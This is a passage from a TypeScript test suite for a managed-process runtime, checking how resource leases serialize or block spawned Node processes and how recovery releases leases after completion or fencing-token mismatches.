      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      origin: { surface: 'check', checkId: 'build-cache-holder' },
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 700)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [buildCacheClaim],
      interactiveWaitMs: 0,
      timeoutMs: 10_000,
      returnHandleImmediately: true,
    });
    expect(holder.completed).toBe(false);
    expect(listActiveLeases(fx.controllerHome, fx.repository.repoId)).toContainEqual(
      expect.objectContaining({
        ownerJobId: `process:${holder.processId}`,
        resourceKey: buildCacheClaim.resourceKey,
      }),
    );

    const boundedOut = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      origin: { surface: 'check', checkId: 'build-cache-short-budget' },
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.exit(0)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [buildCacheClaim],
      leaseWaitMs: 100,
      interactiveWaitMs: 1_000,
      timeoutMs: 10_000,
    });
    expect(boundedOut.completed).toBe(true);
    expect(boundedOut.ok).not.toBe(true);
    expect(String(boundedOut.stderr ?? '')).toContain('PROCESS_LEASE_CONFLICT');
    const boundedRecord = getProcessRecord(fx.controllerHome, fx.repository.repoId, boundedOut.processId);
    expect(boundedRecord).toBeDefined();
    expect(classifyPersistedCheckTerminalEvidence(boundedRecord!, 'package:check:task')).toMatchObject({
      state: 'process_runtime_failed_before_result',
      infrastructureReason: expect.stringContaining('PROCESS_LEASE_CONFLICT'),
    });

    const serialized = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      origin: { surface: 'check', checkId: 'build-cache-waiter' },
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.exit(0)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [buildCacheClaim],
      leaseWaitMs: 2_000,
      interactiveWaitMs: 2_000,
      timeoutMs: 10_000,
    });
    expect(serialized).toMatchObject({ completed: true, ok: true, status: 'succeeded' });
    expect(
      await waitForProcess(fx.controllerHome, fx.repository.repoId, holder.processId, { timeoutMs: 5_000 }),
    ).toMatchObject({ completed: true, ok: true, status: 'succeeded' });
  });

  test('missing and terminal Process lease owners are unknown and never joinable', async () => {
    const fx = fixture();
    bindCanonicalRuntime(fx.controllerHome);
    const claim = {
      resourceKey: `workspace:${fx.repository.activeCheckoutId}`,
      mode: 'write' as const,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
    };
    const terminal = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [],
      timeoutMs: 10_000,
    });
    expect(terminal).toMatchObject({ completed: true, ok: true, status: 'succeeded' });

    for (const ownerJobId of ['process:missing-process-record', `process:${terminal.processId}`]) {
      const acquired = acquireExecutionLeases(fx.controllerHome, fx.repository.repoId, ownerJobId, [claim], {
        visibility: 'durable',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
        ttlMs: 30_000,
      });
      expect(acquired.acquired).toBe(true);
      try {
        const blocked = await spawnManagedProcess({
          controllerHome: fx.controllerHome,
          repoId: fx.repository.repoId,
          checkoutId: fx.repository.activeCheckoutId,
          executionIdentity: executionIdentityForRepository(fx.repository),
          command: {
            kind: 'argv',
            executable: 'node',
            args: ['-e', 'process.stdout.write("must-not-run")'],
            cwd: fx.repoRoot,
          },
          resourceClaims: [claim],
          timeoutMs: 10_000,
        });
        expect(blocked).toMatchObject({
          completed: true,
          ok: false,
          concurrencyWait: { source: 'resource_lease', blockingOwnerRelation: 'unknown' },
        });
        expect(blocked.concurrencyWait?.blockingProcessId).toBeUndefined();
        expect(blocked.stdout).not.toContain('must-not-run');
      } finally {
        releaseExecutionLeases(fx.controllerHome, fx.repository.repoId, ownerJobId);
      }
    }
  });

  test('write claim blocks concurrent write; multiple reads may run', async () => {
    const fx = fixture();
    const claims = claimsForRepositoryCommand(['git', 'status'], fx.repository.repoId, fx.repository.activeCheckoutId);
    // First long-running managed process holds an exact path write.
    const first = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 2500)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey: `path:${fx.repository.activeCheckoutId}:src/contended.ts`, mode: 'write' }],
      interactiveWaitMs: 50,
      timeoutMs: 30_000,
      returnHandleImmediately: true,
    });
    expect(first.completed).toBe(false);
    const record = getProcessRecord(fx.controllerHome, fx.repository.repoId, first.processId);
    expect((record?.leaseRefs?.length ?? 0) > 0).toBe(true);
    expect(record?.resourceClaims).toContainEqual({
      resourceKey: `path:${fx.repository.activeCheckoutId}:src/contended.ts`,
      mode: 'write',
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
    });
    expect(record?.leaseRefs?.[0]).toMatchObject({
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
    });
    const active = listActiveLeases(fx.controllerHome, fx.repository.repoId);
    expect(
      active.some(
        (lease) =>
          lease.ownerJobId === `process:${first.processId}` && lease.checkoutId === fx.repository.activeCheckoutId,
      ),
    ).toBe(true);

    // Concurrent write must not spawn (lease conflict before runner).
    const blocked = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.stdout.write("should-not-run"); process.exit(0)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey: `path:${fx.repository.activeCheckoutId}:src/contended.ts`, mode: 'write' }],
      interactiveWaitMs: 2_000,
      timeoutMs: 10_000,
    });
    expect(blocked.completed).toBe(true);
    expect(blocked.ok).not.toBe(true);
    expect(String(blocked.stderr ?? '') + String(blocked.stdout ?? '')).toMatch(
      /PROCESS_LEASE_CONFLICT|resource busy/i,
    );
    expect(blocked.concurrencyWait).toMatchObject({
      source: 'resource_lease',
      blockingProcessId: first.processId,
      blockingOwnerRelation: 'process_owner',
    });

    const sameWorkDenied = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.stdout.write("must-not-run")'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey: `path:${fx.repository.activeCheckoutId}:src/contended.ts`, mode: 'write' }],
      timeoutMs: 10_000,
    });
    expect(sameWorkDenied).toMatchObject({
      completed: true,
      ok: false,
      concurrencyWait: {
        source: 'resource_lease',
        blockingProcessId: first.processId,
        blockingOwnerRelation: 'process_owner',
      },
    });
    expect(sameWorkDenied.stdout).not.toContain('must-not-run');
    // Process leases cannot materialize the deleted WorkContract authority.
    expect(
      readControlPlaneRecord(fx.controllerHome, 'work_contract', fx.repository.repoId, 'work-lease-a'),
    ).toBeUndefined();

    // Parallel reads against a different resource key (or after release) — hold write finished.
    await waitForProcess(fx.controllerHome, fx.repository.repoId, first.processId, { timeoutMs: 10_000 });
    const after = getProcessRecord(fx.controllerHome, fx.repository.repoId, first.processId);
    expect(after?.leasesReleased).toBe(true);
    expect(
      listActiveLeases(fx.controllerHome, fx.repository.repoId).some(
        (l) => l.ownerJobId === `process:${first.processId}`,
      ),
    ).toBe(false);

    const next = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.stdout.write("next-action")'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey: `path:${fx.repository.activeCheckoutId}:src/contended.ts`, mode: 'write' }],
      timeoutMs: 10_000,
    });
    expect(next).toMatchObject({ completed: true, ok: true });
    expect(next.stdout).toContain('next-action');

    // Two concurrent reads should both acquire.
    const readA = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 800)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey: `path:${fx.repository.activeCheckoutId}:src/contended.ts`, mode: 'read' }],
      interactiveWaitMs: 50,
      timeoutMs: 15_000,
      returnHandleImmediately: true,
    });
    const readB = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'setTimeout(() => process.exit(0), 800)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey: `path:${fx.repository.activeCheckoutId}:src/contended.ts`, mode: 'read' }],
      interactiveWaitMs: 50,
      timeoutMs: 15_000,
      returnHandleImmediately: true,
    });
    expect(readA.completed).toBe(false);
    expect(readB.completed).toBe(false);
    await waitForProcess(fx.controllerHome, fx.repository.repoId, readA.processId, { timeoutMs: 10_000 });
    await waitForProcess(fx.controllerHome, fx.repository.repoId, readB.processId, { timeoutMs: 10_000 });
    void claims;
  });

  test('lease release is exactly once across recover and complete', async () => {
    const fx = fixture();
    const handle = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.exit(0)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey: `workspace:${fx.repository.activeCheckoutId}`, mode: 'write' }],
      interactiveWaitMs: 5_000,
      timeoutMs: 10_000,
    });
    expect(handle.completed).toBe(true);
    const record = getProcessRecord(fx.controllerHome, fx.repository.repoId, handle.processId);
    expect(record?.leasesReleased).toBe(true);
    expect(record?.leaseRefs?.[0]).toMatchObject({
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
    });
    // Re-release via recovery must not throw / leave leases.
    const recovery = recoverManagedProcesses(fx.controllerHome, fx.repository.repoId);
    expect(Array.isArray(recovery.leasesReleased)).toBe(true);
    expect(listActiveLeases(fx.controllerHome, fx.repository.repoId).length).toBe(0);
  });

  test('a new conflicting Process consumes an old Process exit receipt and retries lease acquisition once', async () => {
    const fx = fixture();
    const staleProcessId = 'proc_cutover_receipt_stale';
    const resourceKey = `workspace:${fx.repository.activeCheckoutId}`;
    const exitReceiptPath = join(fx.root, `${staleProcessId}.exit.json`);
    const acquired = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      `process:${staleProcessId}`,
      [{ resourceKey, mode: 'write', checkoutId: fx.repository.activeCheckoutId }],
      {
        ttlMs: 120_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
      },
    );
    expect(acquired.acquired).toBe(true);
    const staleRecord = {
      schemaVersion: 1,
      processId: staleProcessId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'running',
      route: 'managed',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [
        { resourceKey, mode: 'write', repoId: fx.repository.repoId, checkoutId: fx.repository.activeCheckoutId },
      ],
      leaseRefs: acquired.leases,
      interactiveWaitMs: 0,
      timeoutMs: 120_000,
      maxOutputBytes: 1_024,
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      ['terminal' + 'FenceToken']: 1,
      exitReceiptPath,
    } as unknown as Parameters<typeof createProcessRecord>[0];
    createProcessRecord(staleRecord);
    writeFileSync(
      exitReceiptPath,
      JSON.stringify({
        schemaVersion: 1,
        processId: staleProcessId,
        exitCode: 0,
        finishedAt: new Date().toISOString(),
        commandExecutedOnce: true,
      }),
    );

    const next = await spawnManagedProcess({
      controllerHome: fx.controllerHome,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      executionIdentity: executionIdentityForRepository(fx.repository),
      command: {
        kind: 'argv',
        executable: 'node',
        args: ['-e', 'process.stdout.write("after-cutover"); process.exit(0)'],
        cwd: fx.repoRoot,
      },
      resourceClaims: [{ resourceKey, mode: 'write' }],
      interactiveWaitMs: 2_000,
      timeoutMs: 10_000,
    });
    expect(next.completed).toBe(true);
    expect(next.ok).toBe(true);
    expect(next.stdout).toContain('after-cutover');
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, staleProcessId)).toMatchObject({
      status: 'succeeded',
      leasesReleased: true,
    });
    expect(
      listActiveLeases(fx.controllerHome, fx.repository.repoId).some(
        (lease) => lease.ownerJobId === `process:${staleProcessId}`,
      ),
    ).toBe(false);
  });

  test('startup recovery releases terminal leases that were removed from active-index', () => {
    const fx = fixture();
    const processId = 'proc_terminal_index_gap';
    const resourceKey = `workspace:${fx.repository.activeCheckoutId}`;
    const acquired = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      `process:${processId}`,
      [{ resourceKey, mode: 'write', checkoutId: fx.repository.activeCheckoutId }],
      {
        ttlMs: 30_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
      },
    );
    expect(acquired.acquired).toBe(true);
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'running',
      route: 'managed',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [
        { resourceKey, mode: 'write', repoId: fx.repository.repoId, checkoutId: fx.repository.activeCheckoutId },
      ],
      // Legacy records may omit checkoutId in the lease ref. The exact
      // resourceKey plus repo-scoped leaseId still provides safe matching.
      leaseRefs: acquired.leases.map((lease) => ({
        leaseId: lease.leaseId,
        resourceKey: lease.resourceKey,
        fencingToken: lease.fencingToken,
        repoId: lease.repoId,
      })),
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      terminalFenceToken: 1,
    });
    tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 1, {
      status: 'succeeded',
      exitCode: 0,
      finishedAt: new Date().toISOString(),
    });
    expect(recoverManagedProcesses(fx.controllerHome, fx.repository.repoId).leasesReleased).toContain(processId);
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.leasesReleased).toBe(true);
    expect(
      listActiveLeases(fx.controllerHome, fx.repository.repoId).some(
        (lease) => lease.ownerJobId === `process:${processId}`,
      ),
    ).toBe(false);
  });

  test('terminal recovery releases exact leases after the whole release changes', () => {
    const fx = fixture();
    const processId = 'proc_terminal_old_release';
    const resourceKey = `workspace:${fx.repository.activeCheckoutId}`;
    const oldRuntime = bindCanonicalRuntime(fx.controllerHome, 'runtime-old', 'release-old', 'artifact-old');
    const acquired = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      `process:${processId}`,
      [
        {
          resourceKey,
          mode: 'write',
          repoId: fx.repository.repoId,
          checkoutId: fx.repository.activeCheckoutId,
        },
      ],
      {
        ttlMs: 30_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
      },
    );
    expect(acquired.acquired).toBe(true);
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'running',
      route: 'managed',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [
        { resourceKey, mode: 'write', repoId: fx.repository.repoId, checkoutId: fx.repository.activeCheckoutId },
      ],
      leaseRefs: acquired.leases.map((lease) => ({
        leaseId: lease.leaseId,
        resourceKey: lease.resourceKey,
        fencingToken: lease.fencingToken,
        repoId: lease.repoId,
        checkoutId: lease.checkoutId,
      })),
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      terminalFenceToken: 41,
      runtimeInstanceId: oldRuntime.claim.runtimeInstanceId,
      releaseAuthorityRevision: oldRuntime.claim.releaseAuthorityRevision,
      releaseId: oldRuntime.claim.releaseId,
      artifactIdentity: oldRuntime.claim.artifactIdentity,
      workerProtocolVersion: oldRuntime.claim.workerProtocolVersion,
    });
    const completed = tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 41, {
      status: 'succeeded',
      exitCode: 0,
      finishedAt: new Date().toISOString(),
    });
    expect(completed.record?.leaseReleaseState).toBe('pending');

    const newAuthority = publishRuntimeRelease(
      fx.controllerHome,
      runtimeManifest(fx.controllerHome, 'release-new', 'artifact-new', 2),
      'terminal-new-release',
    );
    clearRuntimeWriteClaimForTests();
    bindRuntimeWriteClaim({
      controllerHome: fx.controllerHome,
      owner: oldRuntime.owner.record,
      authority: newAuthority,
    });

    const recovery = recoverManagedProcesses(fx.controllerHome, fx.repository.repoId);
    expect(recovery.leasesReleased).toContain(processId);
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.leaseReleaseState).toBe('released');
    expect(
      listActiveLeases(fx.controllerHome, fx.repository.repoId).some(
        (lease) => lease.ownerJobId === `process:${processId}`,
      ),
    ).toBe(false);
    expect(recoverManagedProcesses(fx.controllerHome, fx.repository.repoId).leasesReleased).not.toContain(processId);
  });

  test('terminal recovery preserves leases when the durable fencing token is wrong', () => {
    const fx = fixture();
    const processId = 'proc_terminal_bad_lease_ref';
    const resourceKey = `workspace:${fx.repository.activeCheckoutId}`;
    const acquired = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      `process:${processId}`,
      [{ resourceKey, mode: 'write', checkoutId: fx.repository.activeCheckoutId }],
      {
        ttlMs: 30_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
      },
    );
    expect(acquired.acquired).toBe(true);
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'running',
      route: 'managed',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [
        { resourceKey, mode: 'write', repoId: fx.repository.repoId, checkoutId: fx.repository.activeCheckoutId },
      ],
      leaseRefs: acquired.leases.map((lease) => ({
        leaseId: lease.leaseId,
        resourceKey: lease.resourceKey,
        fencingToken: lease.fencingToken + 1,
        repoId: lease.repoId,
        checkoutId: lease.checkoutId,
      })),
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      terminalFenceToken: 42,
    });
    tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 42, {
      status: 'succeeded',
      exitCode: 0,
      finishedAt: new Date().toISOString(),
    });

    const recovery = recoverManagedProcesses(fx.controllerHome, fx.repository.repoId);
    expect(recovery.leasesReleased).not.toContain(processId);
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)).toMatchObject({
      leaseReleaseState: 'pending',
      leaseReleaseFailure: {
        code: 'TERMINAL_PROCESS_LEASE_FENCE_MISMATCH',
        attempts: 1,
      },
    });
    expect(
      listActiveLeases(fx.controllerHome, fx.repository.repoId).some(
        (lease) => lease.ownerJobId === `process:${processId}`,
      ),
    ).toBe(true);
  });

  test('terminal lease release failure remains visible and ordinary observation retry clears it', () => {
    const fx = fixture();
    const processId = 'proc_terminal_retryable_lease_release';
    const resourceKey = `workspace:${fx.repository.activeCheckoutId}`;
    const acquired = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      `process:${processId}`,
      [{ resourceKey, mode: 'write', checkoutId: fx.repository.activeCheckoutId }],
      {
        ttlMs: 30_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
      },
    );
    expect(acquired.acquired).toBe(true);
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'running',
      route: 'managed',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [
        { resourceKey, mode: 'write', repoId: fx.repository.repoId, checkoutId: fx.repository.activeCheckoutId },
      ],
      leaseRefs: acquired.leases.map((lease) => ({
        leaseId: lease.leaseId,
        resourceKey: lease.resourceKey,
        fencingToken: lease.fencingToken + 1,
        repoId: lease.repoId,
        checkoutId: lease.checkoutId,
      })),
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      terminalFenceToken: 43,
    });
    tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 43, {
      status: 'succeeded',
      exitCode: 0,
      finishedAt: new Date().toISOString(),
    });

    expect(recoverManagedProcesses(fx.controllerHome, fx.repository.repoId).leasesReleased).not.toContain(processId);
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.leaseReleaseFailure).toMatchObject({
      code: 'TERMINAL_PROCESS_LEASE_FENCE_MISMATCH',
      attempts: 1,
    });

    updateProcessRecord(
      fx.controllerHome,
      fx.repository.repoId,
      processId,
      {
        leaseRefs: acquired.leases.map((lease) => ({
          leaseId: lease.leaseId,
          resourceKey: lease.resourceKey,
          fencingToken: lease.fencingToken,
          repoId: lease.repoId,
          checkoutId: lease.checkoutId,
        })),
      },
      { allowTerminal: true },
    );
    const observed = getProcessHandle(fx.controllerHome, fx.repository.repoId, processId);
    expect(observed).toMatchObject({ processId, completed: true });
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)).toMatchObject({
      leaseReleaseState: 'released',
      leasesReleased: true,
    });
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.leaseReleaseFailure).toBeUndefined();
    expect(
      listActiveLeases(fx.controllerHome, fx.repository.repoId).some(
        (lease) => lease.ownerJobId === `process:${processId}`,
      ),
    ).toBe(false);
  });

  test('recovery does not release a live process owned by another generation or instance', () => {
    const fx = fixture();
    const processId = 'proc_old_runtime_identity';
    const resourceKey = `workspace:${fx.repository.activeCheckoutId}`;
    const acquired = acquireExecutionLeases(
      fx.controllerHome,
      fx.repository.repoId,
      `process:${processId}`,
      [{ resourceKey, mode: 'write', checkoutId: fx.repository.activeCheckoutId }],
      {
        ttlMs: 30_000,
        visibility: 'ephemeral',
        notifyScheduler: false,
        invalidateProjection: false,
        emitRuntimeEvent: false,
      },
    );
    expect(acquired.acquired).toBe(true);
    const command = defaultProcessIdentityProbe.command(process.pid);
    const processStartTime = defaultProcessIdentityProbe.startTime(process.pid);
    expect(command && processStartTime).toBeTruthy();
    const activeRuntime = bindCanonicalRuntime(fx.controllerHome, 'runtime-new', 'release-new', 'artifact-new');
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'running',
      route: 'managed',
      command: { kind: 'argv', executable: process.execPath, args: [], cwd: fx.repoRoot },
      identity: {
        pid: process.pid,
        processStartTime: processStartTime!,
        executableFingerprint: executableFingerprint(command!),
      },
      resourceClaims: [
        { resourceKey, mode: 'write', repoId: fx.repository.repoId, checkoutId: fx.repository.activeCheckoutId },
      ],
      leaseRefs: acquired.leases.map((lease) => ({
        leaseId: lease.leaseId,
        resourceKey: lease.resourceKey,
        fencingToken: lease.fencingToken,
        repoId: lease.repoId,
        checkoutId: lease.checkoutId,
      })),
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      terminalFenceToken: 1,
      runtimeInstanceId: 'runtime-old',
      releaseAuthorityRevision: activeRuntime.claim.releaseAuthorityRevision,
      releaseId: activeRuntime.claim.releaseId,
      artifactIdentity: activeRuntime.claim.artifactIdentity,
      workerProtocolVersion: activeRuntime.claim.workerProtocolVersion,
    });
    const recovery = recoverManagedProcesses(fx.controllerHome, fx.repository.repoId);
    expect(recovery.recovered).not.toContain(processId);
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)?.status).toBe('running');
    expect(
      listActiveLeases(fx.controllerHome, fx.repository.repoId).some(
        (lease) => lease.ownerJobId === `process:${processId}`,
      ),
    ).toBe(true);
  });

  test('validated Runner receipt performs monotonic terminal CAS while runtime writer is fenced', () => {
    const fx = fixture();
    const processId = 'proc_receipt_terminal_while_fenced';
    const activeRuntime = bindCanonicalRuntime(
      fx.controllerHome,
      'runtime-active',
      'release-active',
      'artifact-active',
    );
    clearRuntimeWriteClaimForTests();
    bindTestRuntimeClaim({
      controllerHome: fx.controllerHome,
      runtimeInstanceId: 'runtime-stale',
      fencingGeneration: activeRuntime.claim.fencingGeneration,
      ownerPid: activeRuntime.owner.record.pid,
      releaseAuthorityRevision: activeRuntime.authority.revision,
      fencingToken: activeRuntime.authority.fencingToken,
      releaseId: activeRuntime.authority.active.releaseId,
      artifactIdentity: activeRuntime.authority.active.artifactIdentity,
      workerProtocolVersion: activeRuntime.authority.active.workerProtocolVersion,
    });
    const exitReceiptPath = join(processLogDir(fx.controllerHome, fx.repository.repoId), `${processId}.exit.json`);
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'starting',
      route: 'managed',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [],
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      terminalFenceToken: 71,
      exitReceiptPath,
    });
    expect(listActiveProcessIds(fx.controllerHome, fx.repository.repoId)).toContain(processId);
    writeFileSync(
      exitReceiptPath,
      `${JSON.stringify({
        schemaVersion: 1,
        processId,
        exitCode: 0,
        finishedAt: new Date().toISOString(),
        commandExecutedOnce: true,
      })}\n`,
    );

    const handle = getProcessHandle(fx.controllerHome, fx.repository.repoId, processId);
    expect(handle).toMatchObject({ status: 'succeeded', contractStatus: 'succeeded', completed: true, ok: true });
    expect(getProcessRecord(fx.controllerHome, fx.repository.repoId, processId)).toMatchObject({
      status: 'succeeded',
      terminalWritten: true,
      exitCode: 0,
    });
    expect(listActiveProcessIds(fx.controllerHome, fx.repository.repoId)).not.toContain(processId);
  });

  test('v2 recovery index tracks only active and terminal lease-release work', () => {
    const fx = fixture();
    const processId = 'proc_recovery_index_membership';
    createProcessRecord({
      schemaVersion: 1,
      processId,
      repoId: fx.repository.repoId,
      checkoutId: fx.repository.activeCheckoutId,
      controllerHome: fx.controllerHome,
      status: 'starting',
      route: 'managed',
      command: { kind: 'argv', executable: 'node', args: ['-e', 'process.exit(0)'], cwd: fx.repoRoot },
      resourceClaims: [{ resourceKey: `workspace:${fx.repository.activeCheckoutId}`, mode: 'read' }],
      interactiveWaitMs: 0,
      timeoutMs: 30_000,
      maxOutputBytes: 1_024,
      startedAt: new Date().toISOString(),
      updatedAt: new Date().toISOString(),
      terminalFenceToken: 1,
      leaseRefs: [
        {
          leaseId: 'LEASE-recovery-index-test',
          resourceKey: `workspace:${fx.repository.activeCheckoutId}`,
          fencingToken: 1,
          expiresAt: new Date(Date.now() + 60_000).toISOString(),
          repoId: fx.repository.repoId,
        },
      ],
    });
    expect(listActiveProcessIds(fx.controllerHome, fx.repository.repoId)).toEqual([processId]);

    const completed = tryCompleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId, 1, {
      status: 'succeeded',
      exitCode: 0,
    });
    expect(completed.ok).toBe(true);
    expect(listActiveProcessIds(fx.controllerHome, fx.repository.repoId)).toEqual([]);
    expect(
      listRecoverableProcessRecords(fx.controllerHome, fx.repository.repoId).map((record) => record.processId),
    ).toEqual([processId]);

    updateProcessRecord(
      fx.controllerHome,
      fx.repository.repoId,
      processId,
      {
        leasesReleased: true,
        leaseReleaseState: 'released',
      },
      { allowTerminal: true },
    );
    expect(listRecoverableProcessRecords(fx.controllerHome, fx.repository.repoId)).toEqual([]);

    const settledIndex = readControlPlaneRecord(
      fx.controllerHome,
      'process_recovery_index',
      fx.repository.repoId,
      'v2',
    );
    expect(deleteProcessRecord(fx.controllerHome, fx.repository.repoId, processId)).toBe(true);
    expect(
